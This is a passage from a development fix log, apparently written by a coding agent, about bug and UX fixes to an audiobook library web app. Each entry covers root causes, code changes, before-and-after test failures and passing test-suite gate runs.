the base, the two lines are `web.py:11517-11518` in `render_detail()`:
`next(... reversed(state.wishlist_all()) ...)` and `_series_shelf(state)["by_path"].get(path)`.
`series.py:786-793` (`aggregate()`: `group_rows(state.series_rows())`, then `state.series_pref_get(key)`
for each group) and `state.py:1344-1351` (`wishlist_all` / `series_pref_get`, now at 1451/1858) match
the evidence.

**Root cause.** The book window is built on every open (`GET /api/detail`). It read every wishlist row
to find at most one job. For one card it also ran the whole series aggregation: every unit's detail
blob, every stored listing, the owned marks, and one locked `series_pref_get` query per series.

**What changed (`audiobind/web.py` only):**
- `render_detail` reads its replacement job with `state.wishlist_replacing([path]).get(path)`. That is
  the same "older job wins" rule as the old `reversed(wishlist_all())` scan (the docstring of
  `wishlist_replacing` says so).
- New `_detail_series_view(state, path)`. It keeps one shelf in `_DETAIL_SHELF`, keyed on:
  - `state.rev()`: units, overrides, ASIN pins and output moves. Every write the shelf reads moves
    `updated_at` or `manifest_rev`. The writes that skip both (note, reopen flag, gone_notice,
    `pin_failures`) change nothing the shelf shows.
  - `state.series_rev()`: listings, series preferences and owned marks.
  - Today's date (`catalog.date.today()`), because `upcoming_release` decides what counts as
    "coming soon".
  - The `State` object, held through a weakref, so a closed database is not kept alive and another
    database is never served this one's shelf.
- The key is read before the build, so a write that lands during the build only makes the next open
  rebuild. A failed build is logged and not kept, and the window renders without a card, as
  `_series_shelf` did. `refresh=False` as before, so no network calls are queued from a book open.
- The `/series` page, `/api/series` and the rail counts still call `_series_shelf` directly. They are
  unchanged.

**Test.** `tests/test_web13_detail_shelf.py` has 8 tests. Two fail at the base (run against a
git-archive copy of `HEAD` with only the new test added, by
`briefs/tools/wq_2026-12-26-web-13_failbefore.py`):

```
FAIL: test_a_second_open_does_not_rebuild_the_shelf_or_query_each_series
AssertionError: Lists differ: [False, False, False] != [False]
FAIL: test_the_replacement_job_is_read_for_this_book_only
AssertionError: every wishlist row
Ran 8 tests in 0.335s
FAILED (failures=2)
```

The other six check that the shelf is rebuilt when it must be. They pass at the base and after the fix:
a library change (a third book shows "you have 3"), a series preference change, a new day, another
database with an identical revision, and a failed build that is not cached. With the fix, all 8 pass.
269 tests in the related modules also pass (series, series_completion, series_source, series_slots,
lows_v0151, render_bulk_reads, audit_p7_detail, audit_p7_library_queries, detail_panel, redownload,
replace_and_convert, overrides and the new file).

**Measured** (`briefs/tools/wq_2026-12-26-web-13_bench.py`: 3,000 books in 600 series, 500 wishlist rows,
the refresher stubbed):

```
base: first open: 609 SQL statements (600 series_prefs, 1 wishlist), 34.6 ms, series card shown: True
base: second open: 609 SQL statements (600 series_prefs, 1 wishlist), 30.5 ms, series card shown: True
base: third open: 609 SQL statements (600 series_prefs, 1 wishlist), 29.8 ms, series card shown: True
fix: first open: 612 SQL statements (600 series_prefs, 1 wishlist), 32.4 ms, series card shown: True
fix: second open: 9 SQL statements (0 series_prefs, 1 wishlist), 0.3 ms, series card shown: True
fix: third open: 9 SQL statements (0 series_prefs, 1 wishlist), 0.2 ms, series card shown: True
```

The one wishlist statement now returns this book's job, not all 500 rows.

**Gate** (`briefs/tools/wq_2026-12-26-web-13_gate.py a9807ab`, isolated git-archive copy; logs in
`/opt/data/briefs/gates/wq-2026-12-26-web-13-a9807ab/`):

```
gate for a9807ab (isolated copy /opt/data/briefs/gates/wq-2026-12-26-web-13-a9807ab/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5156 tests in 1175.947s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

Full `ruff check --statistics audiobind/web.py` is the same at the base and the fix: 269 E501, 1 UP032,
1 UP037, 1 I001. The new test file is ruff-clean.

**Needs decision:** none.

**Left for the owner (not part of this finding):**
- `rev()` uses `MAX(updated_at)`. If the clock steps backward, a write may not move it. A book window
  could then show an out-of-date series card until the next change. The page poll already has this
  limit.
- A shelf rebuild still runs one `series_pref_get` query per series. The `/series` page and the rail's
  Series count also rebuild on every render. A bulk preference read would fix both. That is a separate
  change.
- No doc updated: nothing a user sees changed.

# FIXES — pass/wq-2026-12-26-web-12

## 2026-12-26-web-12 — MED BUG — Large search queries can break the library page

Target `pass/wq-2026-12-26-web-12` in `/opt/data/wt-wq-2026-12-26-web-12`, base `0a222ef`, fix commit
`f2978ad`. Source `review-2026-12-26-web-2a6c08f.md`. The cited `audiobind/state.py:872-876` resolved at
the base exactly as quoted. `_library_scope` ran `for term in terms` and appended one
`instr(...) > 0` clause per word, then `" AND ".join(clauses)`. The brief's `web.py:11693-11707` had
drifted. At the base, that range is the metadata editor. The search terms enter at `render()`,
`web.py:12059` (`"terms": search_terms(query)`), and that is the only caller that passes terms
(`render` from the `/` handler, `params.get("q", "")`).

**Reproduced at the base** (one book, `web.render(state, query=<n words>)`, SQLite 3.53.1):

```
100 ok
500 ok
999 OperationalError Expression tree is too large (maximum depth 1000)
1000 OperationalError Expression tree is too large (maximum depth 1000)
2000 OperationalError Expression tree is too large (maximum depth 1000)
5000 OperationalError Expression tree is too large (maximum depth 1000)
```

**Root cause.** The search word count had no bound. Each word adds one level of AND nesting to the
WHERE, so somewhere under 1,000 words the WHERE passes SQLite's `SQLITE_MAX_EXPR_DEPTH` (1000), and
`library_page` raises from inside `render`.

**What changed:**
- `audiobind/state.py`:
  - New `MAX_SEARCH_TERMS = 32`, with a comment that says why.
  - `_library_scope` raises `ValueError("a library search may have at most 32 words, not N")` before
    it builds any SQL. That covers all three users: `library_page`, `library_series` and `library_row`.
- `audiobind/web.py` (`render`):
  - Counts the words once. Past the limit, `render` runs no query at all: no `library_page` (including
    the re-query for a page past the end), no `library_series` and no deep-link `library_row`. The
    selection is empty on page 1.
  - The table's empty line says `This search has 1,000 words; a search can have at most 32. Shorten it
    and search again.` The search box keeps the text so it can be shortened. A search at or under the
    limit behaves exactly as before.
- `docs/using.md`: the filter-bar paragraph now says a book matches when every word is in its title,
  author or folder, and that a search can have up to 32 words. A longer one is not run, and the list
  says how many words it had.

The client-side box filter (`abFilters`/`abRowMatches`) builds no SQL and was not changed.

**Test:** new `tests/test_web12_search_word_limit.py`, 6 tests:
- `test_a_thousand_words_render_a_page_that_says_why_and_shows_no_books`: the page renders with the
  message, no rows, and the search box still present.
- `test_the_refused_search_never_reaches_sqlite_even_on_a_later_page`: `library_page`,
  `library_series` and `library_row` are patched to raise. With 33 words, `?page=7` and a `book=` deep
  link, none of them is called.
- `test_a_search_at_the_limit_still_runs_and_finds_the_book`: 32 words still search and find the book.
- `test_an_ordinary_search_with_no_hit_keeps_its_plain_line`.
- `test_the_state_layer_refuses_too_many_words_before_building_sql`: covers all three state methods,
  and checks that exactly 32 still runs.
- `test_the_limit_sits_far_below_sqlites_expression_depth`.

Before the fix: the new test file was copied into a `git archive 0a222ef` copy, with only
`MAX_SEARCH_TERMS = 32` appended to its `state.py` so that the import resolves:

```
ERROR: test_a_thousand_words_render_a_page_that_says_why_and_shows_no_books (...SearchWordLimit...)
sqlite3.OperationalError: Expression tree is too large (maximum depth 1000)
ERROR: test_the_state_layer_refuses_too_many_words_before_building_sql (...SearchWordLimit...)
sqlite3.OperationalError: Expression tree is too large (maximum depth 1000)
FAIL: test_the_refused_search_never_reaches_sqlite_even_on_a_later_page (...SearchWordLimit...)
AssertionError: a refused search must not be queried
Ran 6 tests in 0.105s
FAILED (failures=1, errors=2)
```

After the fix: `Ran 6 tests in 0.179s`, `OK`. The 1000/2000/5000-word reproduction above now prints
`ok` for every size. Preflight, run before the gate, covered the new file,
`test_audit_p7_library_queries` and the 9 test modules that read `docs/`: `Ran 309 tests in 382.215s`,
`OK`.

**Gate** for `f2978ad`, run on an isolated `git archive` copy
(`/opt/data/briefs/gates/wq-2026-12-26-web-12-f2978ad/`, logs `suite.log`, `verify.log`, `ruff.log`,
`summary.txt`; runner `/opt/data/briefs/tools/wq_2026-12-26-web-12_gate.py`):

```
$ python3 -m unittest discover -s tests -q
  Ran 5136 tests in 1206.713s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

The 5136 tests are web-11's 5130 plus the 6 new ones. Full `ruff check --statistics` on the worktree:
1048 E501 (the same as web-11, baseline 1132) and 0 invalid-syntax. On the changed files, ruff matches
the base exactly (state.py + web.py: 284 E501, 1 UP032, 1 UP037, 1 I001 at both). The new test file
is clean, and no added line is over 110 characters.

Not run:
- `tests.matchbench`, because nothing in matching, tiering or unit selection changed.
- A browser check, because the sandbox has no browser. The only UI change is one server-rendered
  sentence in the empty row, and the test covers it.

**Needs decision:** the limit itself. 32 is my choice. It is far above any real title, author or folder
search, and far below the ~1,000 depth at which SQLite fails. The owner may prefer another number;
only `state.MAX_SEARCH_TERMS` and the "32" in `docs/using.md` would change. Also by choice, an
over-limit search shows no books. It does not quietly search the first 32 words, because that would
show books matching only part of what was typed.

## 2026-12-26-web-11 — MED BUG — A failed overlap check permits an output write probe

Target `pass/wq-2026-12-26-web-11` in `/opt/data/wt-wq-2026-12-26-web-11`, base `e92f125`, fix commit
`f93449d`. Source `review-2026-12-26-web-2a6c08f.md`. The cited `audiobind/overview.py:70-76` resolved at
the base exactly as quoted: `_output_overlaps_library()` returned `False` on `OSError`, and
`check_library()` went on to `os.open(probe, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)`.

**Root cause.** "Could not resolve a root" was treated as "the folders are apart". Every caller that asks
before writing (`check_library`, `_output_probe_ok` for the first-run page, `run_library_check` for the
Check button) then wrote a probe without ever comparing the output folder with the read-only library. One
realistic trigger: a relative root while the process's working directory has been deleted. `resolve()`
raises `FileNotFoundError` while the absolute output folder stays accessible. Python 3.10-3.12 (the image
runs `python:3.12-slim`) also raise `RuntimeError`, not `OSError`, for a symlink loop. The old code did
not catch that, so the page crashed instead.

**What changed:**
- `audiobind/overview.py`:
  - New `_output_overlap()` gives `True`, `False`, or `None` when either root cannot be resolved. It
    catches `OSError` and `RuntimeError`.
  - `_output_overlaps_library()` is now `_output_overlap() is not False`. An unresolved root counts as
    overlapping (fails closed), so all three write paths skip the probe. `run_library_check` leaves the
    memo alone because it writes nothing.
  - `check_library()` and `library_tile()` say the folder "could not be compared with the library
    folder" instead of claiming an overlap. Both stay amber.
  - `first_run_folders()` gets a new output reason, `"uncompared"`.
- `audiobind/web.py` (`_folder_rows`): adds the first-run sentence for `"uncompared"`. It uses the
  existing `WIZARD_OUTPUT_MISSING` fix text.
- `docs/using.md`: the Check button sentence now says it also refuses when the output folder cannot be
  compared with the library.

**Test:** new `tests/test_web_11_overlap_unresolved.py`. The library root is `Path("library")` and the
cwd is deleted, so resolving really raises with no mock. `os.open` is wrapped to spy on it.
- `test_the_library_root_really_cannot_be_resolved` checks the setup: resolve raises, the output is a
  directory, the overlap is `None`, and the folders count as overlapping.
- `test_check_button_writes_nothing_and_says_why` runs `run_library_check`: no `os.open`, the output
  folder stays empty, the result is amber "could not be compared", and the memo stays empty.
- `test_first_run_page_writes_nothing_and_says_why` runs `first_run_folders` and `web._folder_rows`: no
  `os.open`, the reason is `"uncompared"`, and the row does not say "overlap.".
- `test_tile_is_amber_and_does_not_claim_an_overlap`.
- `SymlinkLoopSkipsTheProbe.test_runtime_error_counts_as_unresolved` uses a mocked `RuntimeError` from
  `Path.resolve`, the same thing 3.12 raises for a symlink loop.

Before the fix (the new test file copied into a `git archive e92f125` copy):

```
ERROR: test_runtime_error_counts_as_unresolved (...SymlinkLoopSkipsTheProbe...)
AttributeError: module 'audiobind.overview' has no attribute '_output_overlap'
ERROR: test_the_library_root_really_cannot_be_resolved (...UnresolvedRootSkipsTheProbe...)
AttributeError: module 'audiobind.overview' has no attribute '_output_overlap'
FAIL: test_check_button_writes_nothing_and_says_why (...UnresolvedRootSkipsTheProbe...)
AssertionError: Expected 'open' to not have been called. Called 1 times.
FAIL: test_first_run_page_writes_nothing_and_says_why (...UnresolvedRootSkipsTheProbe...)
AssertionError: Expected 'open' to not have been called. Called 1 times.
FAIL: test_tile_is_amber_and_does_not_claim_an_overlap (...UnresolvedRootSkipsTheProbe...)
AssertionError: 'green' != 'amber'
Ran 5 tests in 0.012s
FAILED (failures=3, errors=2)
```

The two `Called 1 times` lines reproduce the finding. At the base, both the Check button and the first-run
page wrote a probe while the library root was unresolved.

After the fix, with the related files (`test_web_11_overlap_unresolved`, `test_overview_tiles`,
`test_first_run_probe`, `test_first_run_checklist`): `Ran 71 tests in 1.804s`, `OK`.

**Gate** for `f93449d`, run on an isolated `git archive` copy
(`/opt/data/briefs/gates/wq-2026-12-26-web-11-f93449d/`, logs `suite.log`, `verify.log`, `ruff.log`,
`summary.txt`):

```
$ python3 -m unittest discover -s tests -q
  Ran 5130 tests in 1188.620s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py   (last stdout line)
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

verify-page's stderr carries server log lines after the verdict. One is `watcher test (tracker) failed:
AssertionError`, which comes from its own "fails closed" tracker check. The same line appears on a base
copy, so the gate reads the last stdout line. Full `ruff check --statistics` on the worktree: 1048 E501
(baseline 1132), 0 invalid-syntax. The changed files add no line over 110 characters (overview.py 0 → 0,
web.py 279 → 279, new test 0).

Not run: `tests.matchbench`, because nothing in matching, tiering or unit selection changed. No browser
check either, because the sandbox has no browser and the only UI change is one sentence of
server-rendered text, which `_folder_rows` covers in the test.

**Needs decision:** none. The pipeline's own startup check (`config.py`, `self.library_root.resolve()`
before the nested-roots test) does not catch the error. An unresolved root there raises and stops
startup, so it already fails closed. That is outside this finding and was not changed.

## 2026-12-26-web-10 — MED UX — Long descriptions can stay clipped after switching to Overview

Target `pass/wq-2026-12-26-web-10` in `/opt/data/wt-wq-2026-12-26-web-10`, base `da14d0d`, fix commit
`a21edf4`. Source `review-2026-12-26-web-2a6c08f.md`. The brief's line numbers had drifted. At the base,
the cited `web.py:2310-2311` was at `web.py:2357-2358` (`abBookTab(...)` then `abLoadSynopsis(section)` in
`abLoadBook`). The evidence held at the base. `abSynMoreState` set
`more.hidden = body.scrollHeight <= body.clientHeight + 4` when the description arrived, and `abBookTab`
only toggled `panel.hidden`.

**Root cause.** A review or held book opens on Match, so the synopsis usually arrives while the Overview
panel is hidden. A hidden element has no box, so both heights are 0 and Show more stays hidden. Nothing
measured the synopsis again after that, so switching to Overview left a long description clipped with no
way to expand it.

**What changed** (`audiobind/web.py`, page script only):
- `abBookTab`: when it shows a panel that contains a synopsis (`.ab-bw-syn`), it calls
  `abSynMoreState` on it. The measurement happens after the panel is visible.
- `abSynMoreState`: the first time it runs for a synopsis box, it attaches one `ResizeObserver` to the
  synopsis body (only if `typeof ResizeObserver === 'function'`). That observer calls `abSynMoreState`
  again. A layout change measures again: the panel appearing, a window resize or a late-loading font.
  There is one observer per box (`box.abSynSeen`), not one per call. The observer goes away with the
  window body when the book window closes.
- No markup, CSS or server change. No user doc describes this button, so no doc changed.

**Test:** new `tests/test_web_10_synopsis_measure.py`. It runs the real `abSynMoreState` and `abBookTab`
in Node with a fake layout in which every height is 0 inside a hidden panel.
- `test_show_more_appears_when_overview_is_shown` has no ResizeObserver. A book opens on Match and its
  600px synopsis arrives (Show more hidden). Switching to Overview must show Show more.
- `test_layout_changes_measure_again` adds a fake ResizeObserver. The body is observed exactly once. A
  resize that makes the text fit hides Show more, and a resize that clips it again shows it.

Before the fix (the base `abSynMoreState` and `abBookTab` swapped into `web.SCRIPT` in-process):

```
FAIL: test_layout_changes_measure_again (tests.test_web_10_synopsis_measure.SynopsisMeasuredWhenShown...)
AssertionError: True is not false : {'while_hidden': True, 'after_switch': True, 'observes_body': False, 'after_widen': True, 'after_narrow': True, 'observers': 0}
FAIL: test_show_more_appears_when_overview_is_shown (tests.test_web_10_synopsis_measure.SynopsisMeasuredWhenShown...)
AssertionError: True is not false : Show more stayed hidden after switching to Overview
Ran 2 tests in 0.044s
FAILED (failures=2)
```

After the fix, the new file gives `Ran 2 tests`, `OK`. The neighbouring page-script tests
(`test_audit_p1 test_library_redesign test_audit_p7_detail test_non_json_refusal` plus the new file) give
`Ran 102 tests`, `OK`.

**Gate** (runner `/opt/data/briefs/tools/wq_2026-12-26-web-10_gate.py a21edf4`, a `git archive` copy of
the commit; logs in `/opt/data/briefs/gates/wq-2026-12-26-web-10-a21edf4/`):

```
gate for a21edf4 (isolated copy /opt/data/briefs/gates/wq-2026-12-26-web-10-a21edf4/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5125 tests in 1204.575s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

No line added in this pass is over 110 characters, so there are no new E501 findings. matchbench was not
run: nothing here touches matching, tiering or unit selection. Not checked in a real browser: there is no
Chromium or Playwright in this sandbox.

**Needs decision (seen, not changed — outside this finding):** the button cannot collapse the text again
after it has been expanded, and this behaviour predates this pass (since `2dab58f`). `abSynMore` removes
the clamp, sets the label to **Show less**, then calls `abSynMoreState`. That function hides the button
whenever the body is not clamped, so **Show less** is never seen. The new measurements keep that existing
outcome rather than change it. The owner should decide whether expanding is meant to be one-way (then the
"Show less" label is dead code) or whether Show less should stay visible.

Nothing was pushed, merged, tagged, bumped or deployed.

---

# FIXES — pass/wq-2026-12-25-ux-9

## 2026-12-25-ux-9 — MED UX — The setup guide sends an unfinished installation to a missing Wishlist

Target `pass/wq-2026-12-25-ux-9` in `/opt/data/wt-wq-2026-12-25-ux-9`, base `d7e6eb9`, fix commit
`26bc9b1`. Source `review-2026-12-25-ux-d9fa97c.md`. The brief's line numbers had drifted. At the base, the
Done step's **Open your wishlist** button was at `web.py:10339` (the cited `9923-9925` now points at
`_wizard_step3`), and the silent Library fallback for `/wishlist` and `/discover/wishlist` was at
`web.py:14514-14518`. The evidence held at the base: the button was unconditional, and the route rendered
`render(self.state, "", "")` (the Library) whenever `watcher.configured()` was false.

**Root cause.** The wishlist only exists once every tracker setting in `WATCHER_REQUIRED` is set; the route
already tested `watcher.configured()`. The Done step did not apply that test. It always offered **Open your
wishlist**, even next to *"Not fetching yet."* and a *"still missing ..."* tracker line. Following the link
then landed on the Library with nothing to say why.

**What changed** (`audiobind/web.py`):
- `_wizard_done`: the main button uses the route's own test, `watcher.configured()`. While the tracker is
  unfinished it reads **Finish tracker setup** (`id="ab-wiz-tracker"`) and links to `?step=4`, where the
  boxes are. Once the tracker settings are complete it is **Open your wishlist** as before.
  `wizard.tracker_missing()` and `watcher.missing_settings()` both read `WATCHER_REQUIRED`, so the button
  and the route cannot disagree.
- New `render_wishlist_unavailable(state)`. `/wishlist` and `/discover/wishlist` without the tracker now
  return a page titled **Wishlist not set up yet** instead of the Library. It uses the same rail, which still
  has no Wishlist link. The page says *"The wishlist needs your tracker."*, explains why, names the step 4
  boxes still empty (*"Still empty: Session cookie."*), says the library is not affected, and offers
  **Finish tracker setup** (step 4) and **Back to the Library**. It reuses the Discover page script, whose
  load hooks all check that their elements exist first, so nothing runs on this page.
- Docs: `docs/acquisition.md` (Done screen) and `docs/using.md` (Wishlist tab) describe the new button
  and page.
- `docs/verify-page.py`: the check *"wizard: the end state renders, names what is missing and links on"*
  used to require `href="/discover/wishlist"` on a Done page where the tracker is unfinished. That is the
  bug itself. The check now requires **Finish tracker setup** to step 4 and no wishlist link.

**Tests:**
- `tests/test_wizard_step4.py` `TestTheEnd`, new
  `test_an_unfinished_tracker_offers_finish_tracker_setup_not_the_wishlist`: with nothing set up, the page
  has Finish tracker setup → step 4 and no wishlist link. After `complete()` it has Open your wishlist and
  no Finish tracker setup.
- `tests/test_wishlist_tab.py` `TestRoutes`: `test_wishlist_falls_back_to_the_library_page_without_mam` is
  renamed `test_wishlist_without_mam_explains_the_prerequisite`. It now covers both paths and asserts the
  heading, the explanation, the empty box and the step 4 link. The old "no Wishlist h1, no /wishlist link"
  assertions are kept.

Before the fix (the base `web.py` checked out over the fix commit, the two new tests only, then restored):

```
FAIL: test_wishlist_without_mam_explains_the_prerequisite (tests.test_wishlist_tab.TestRoutes...)
AssertionError: b'<h1>Wishlist not set up yet</h1>' not found in b'<!doctype html>...
FAIL: test_an_unfinished_tracker_offers_finish_tracker_setup_not_the_wishlist (tests.test_wizard_step4.TestTheEnd...)
AssertionError: 'id="ab-wiz-tracker" href="/setup/downloading?step=4">Finish tracker setup</a>' not found in ...
Ran 2 tests in 1.063s
FAILED (failures=2)
```

After the fix: `python3 -m unittest tests.test_wishlist_tab tests.test_wizard_step4` gives `Ran 55 tests`,
`OK`. The doc-reading tests (`test_book_tabs_doc test_csrf test_onboarding_copy test_search_category
test_setup_checks`) give `Ran 190 tests`, `OK`.

**Gate** (runner `/opt/data/briefs/tools/wq_2026-12-25-ux-9_gate.py 26bc9b1`, a `git archive` copy of the
commit; logs in `/opt/data/briefs/gates/wq-2026-12-25-ux-9-26bc9b1/`):

```
gate for 26bc9b1 (isolated copy /opt/data/briefs/gates/wq-2026-12-25-ux-9-26bc9b1/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5118 tests in 1198.176s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

An earlier gate run on `6a1f36f` (the same fix without the `verify-page.py` update) had a green suite
(`Ran 5118 tests`, `OK`) but verify-page failed:
`FAILURES: ['wizard: the end state renders, names what is missing and links on']`. That is the stale
assertion described above. It was fixed in the same commit, giving `26bc9b1`. Two earlier gate starts on
`7c2c3a6` and `8f7af34` were stopped before finishing, to fold in the doc edits and to rewrap five lines
that were over 110 characters. No line added in this pass is over 110 characters, so there are no new E501
findings. matchbench was not run: nothing here touches matching, tiering or unit selection.

**Needs decision:** none. Nothing was pushed, merged, tagged, bumped or deployed.

---

# FIXES — pass/wq-2026-12-25-ux-8

## 2026-12-25-ux-8 — MED UX — The watcher can say Ready while it is blocked

Target `pass/wq-2026-12-25-ux-8` in `/opt/data/wt-wq-2026-12-25-ux-8`, base `722212a`, fix commit
`7f6904b`. Source `review-2026-12-25-ux-d9fa97c.md`. The brief's `web.py` line numbers had drifted. At the
base, the Ready line was at `web.py:8148-8154` (the cited `7767-7778` now points at the watcher form
helpers), the guard banners were at `web.py:8041-8053`, and `overview.watching_tile` was at
`overview.py:255-271` as cited. The evidence still held at the base.

**Root cause.** The Watcher header made its own guess at whether a cycle would fetch anything. It printed
*"Ready. Add a book: Discover books → Add to wishlist."* whenever `s["enabled"] and not s["paused"]`. The
Watching tile, a few lines below, applied three holds in order: pause, the IP guard (`blocked`, or
`unknown` after a check), and download preview. So with a blocked address the same page said both
*"Stopped: the tracker would not see the allowed address."* and *"Ready."*. With preview on it said
*Ready* even though nothing would be downloaded.

**What changed** (`audiobind/overview.py`, `audiobind/web.py`):
- New `overview.watch_hold(s)` returns `"paused"`, `"guard"`, `"preview"` or `None`. This is the single
  rule. `watching_tile` now reads it instead of testing the conditions inline. Its wording and order are
  unchanged.
- The Watcher header reads the same `watch_hold`:
  - nothing holds the watcher: the *Ready.* line, unchanged.
  - IP guard: no *Ready.* line. Instead: *"Not fetching: stopped by the IP guard. Nothing on the wishlist
    is searched or downloaded until you <fix>; the next cycle carries on by itself."* For `blocked`,
    <fix> is: update "Only reach the tracker from one IP" to the address you really want, or start your
    VPN container (or fix TRACKER_PROXY). For an `unknown` result after a check, <fix> is: check that
    your VPN container is running and TRACKER_PROXY is right. Both wordings come from the existing guard
    banner.
  - preview on: *Ready.* is hidden and *"Not downloading: tracker download preview is on. Wanted books
    are searched for and reported, never downloaded. Turn off Preview tracker downloads above to fetch
    them."* is shown. The preview switch saves without a reload, so the page draws both lines and
    `abWatcherDry` swaps them. The swap only happens when both elements exist.
  - paused: unchanged. There is no Ready line, and the Status row says *Paused* beside the Resume
    button.
- One behaviour change in the tile: an `egress_guard` of `"blocked"` with no `egress_checked_at` now turns
  the Watching tile amber. The guard banner already showed *Stopped* in that case, so the tile and the
  header now agree. `watcher.status()` only reports `blocked` when an IP was seen, so in practice this
  comes with a check time anyway.
- No doc describes the Ready line (I grepped `docs/*.md` and `README.md`), so no doc was changed.

**Tests:**
- `tests/test_onboarding_copy.py` `TestWishlistTabHint`, 6 new tests:
  - blocked: says Stopped, has no Ready line, the held line gives the blocked fix, and the tile agrees.
  - an unverifiable guard after a check: the held line gives the VPN/TRACKER_PROXY fix.
  - a guard not checked yet: still Ready.
  - preview on: Ready is hidden and the preview line is shown.
  - preview off: the preview line is drawn hidden.
  - paused: none of the three lines.
- `tests/test_watcher_tiles.py`: one new test, `test_watch_hold_is_the_one_rule_for_the_tile_and_the_header`
  (precedence and each condition).
- `tests/test_two_dry_runs.py`: the `abWatcherDry` node harness now stubs `ab-watch-ready` and
  `ab-watch-preview-hold` and asserts that they swap on each saved state.

Before the fix (the new test files on a `git archive 722212a` copy):
`python3 -m unittest tests.test_onboarding_copy tests.test_watcher_tiles tests.test_two_dry_runs`

```
ERROR: test_watch_hold_is_the_one_rule_for_the_tile_and_the_header (tests.test_watcher_tiles.TestTileLogic...)
FAIL: test_a_blocked_address_says_stopped_and_how_to_recover_not_ready (tests.test_onboarding_copy...)
FAIL: test_a_guard_that_could_not_check_says_stopped_not_ready (tests.test_onboarding_copy...)
FAIL: test_preview_off_draws_its_twin_hidden_for_the_switch (tests.test_onboarding_copy...)
FAIL: test_preview_on_hides_ready_and_says_how_to_fetch (tests.test_onboarding_copy...)
FAIL: test_settings_script_switches_preview_and_reports_the_saved_state (tests.test_two_dry_runs...)
Ran 101 tests in 5.698s
FAILED (failures=5, errors=1)
```

The not-checked-yet and paused tests pass at the base on purpose. They guard against over-correcting.
After the fix the same command gives `Ran 101 tests in 5.659s` / `OK`.

**Gate** (`python3 -I /opt/data/briefs/tools/wq_2026-12-25-ux-8_gate.py 7f6904b`, an isolated
`git archive` copy, logs in `/opt/data/briefs/gates/wq-2026-12-25-ux-8-7f6904b/`):

```
gate for 7f6904b (isolated copy /opt/data/briefs/gates/wq-2026-12-25-ux-8-7f6904b/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5117 tests in 1148.674s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

The first gate run was on `880c106`, the same change before I wrapped 8 added lines that were over 110
columns. It gave the same result (`Ran 5117 tests in 1159.722s` / `OK`, `FAILURES: none`, `All checks
passed!`). After the amend, none of the added lines in `git diff 722212a 7f6904b` is over 110 columns, so
the E501 baseline does not grow. `python3 -m tests.matchbench` was not run: no matching, tiering or
unit-selection code changed.

**Not checked:** there is no browser in this sandbox, so nothing was checked visually. The `hidden`
toggle is covered by the node harness. `.ab-acct-who` sets no `display`, so `[hidden]` takes effect.

**Needs decision:** none. Possibly for the owner, but outside this finding: *Download wishlist* (run one
cycle now) stays enabled while the IP guard is blocking. The cycle would stop at the guard, as the
review describes, so I left it alone.

## 2026-12-25-ux-7 — MED UX — A failed re-check can give the wrong reason for holding a book

Target `pass/wq-2026-12-25-ux-7` in `/opt/data/wt-wq-2026-12-25-ux-7`, base `e179e45`, fix commit
`c789e8b`. Source `review-2026-12-25-ux-d9fa97c.md`. The brief's line numbers had drifted. At the base:
- The banner is at `web.py:11497-11526`. The cited `web.py:11188-11216` no longer points at it.
- `advice.short_reason`'s held branch is at `advice.py:219-239`.

The evidence still held at the base.

**Root cause.** The re-check banner made its own guess at why a book was held. It checked for a
narrator conflict, and every other held row got *"Re-checked — still not a runtime match. This
edition still disagrees with the catalog runtime."* A missing disc (`incomplete book: …`, held before
any catalog lookup) is a different reason. So are an unsafe name, a catalog miss, an unreadable file
and an unmeasured file. The row, the group and *Why it's paused* all read that reason from
`advice.short_reason`, but the banner did not. The banner was also placed in the **Overview** panel,
while a held book opens on **Match** (`NEEDS_MATCH_STATUSES`). So the two contradicting texts sat on
different tabs.

**What changed** (`audiobind/web.py`, `docs/using.md`, `tests/test_recheck_banner_reason.py`):
- The held banner now calls `short_reason(...)`, the same call the row uses.
  - `narrator_conflict` keeps its narrator wording.
  - `runtime_short` / `runtime_long` / `runtime_gap` keep "still not a runtime match".
  - `incomplete_book` → "a disc or part is still missing"; `unsafe_name` → "a file name is still
    unsafe"; `no_catalog_match` → "still no catalog match"; `damaged_files` → "a source file still
    can't be read"; `unmeasured` → "a file still can't be measured".
  - Any future key gets "still held: <its row label>", never a runtime claim.
- Placement: for a book that opens on Match (review, held), the banner renders at the top of the Match
  panel, above *Why it's paused*. A failed book opens on Overview, so its banner stays there beside
  *What Audiobind recorded*.
- `docs/using.md` (book window section) describes the *Re-checked* line and where it appears.

**Test** (`tests/test_recheck_banner_reason.py`, 7 tests): a missing disc is not called a runtime
mismatch; each non-runtime hold names its own reason (4 subtests); a runtime hold keeps the runtime
banner; the held banner is in the Match panel, not Overview, and comes before `class="explain"`; a
review banner is on Match; a failed re-check's banner stays on Overview; no banner without a re-check.

Before the fix (test file only, `web.py` at base), `python3 -m unittest tests.test_recheck_banner_reason`
gave `Ran 7 tests`, `FAILED (failures=7)`. Those 7 failures, counting subtests, came from 4 test methods:
- `test_a_missing_disc_is_not_called_a_runtime_mismatch`
- `test_each_non_runtime_hold_names_its_own_reason`: unsafe name, no catalog match, unreadable, unmeasured
- `test_the_held_banner_sits_with_the_explanation_on_match`
- `test_a_review_banner_is_on_match_too`

The 3 guard tests passed both before and after. That run used an earlier version of the test file,
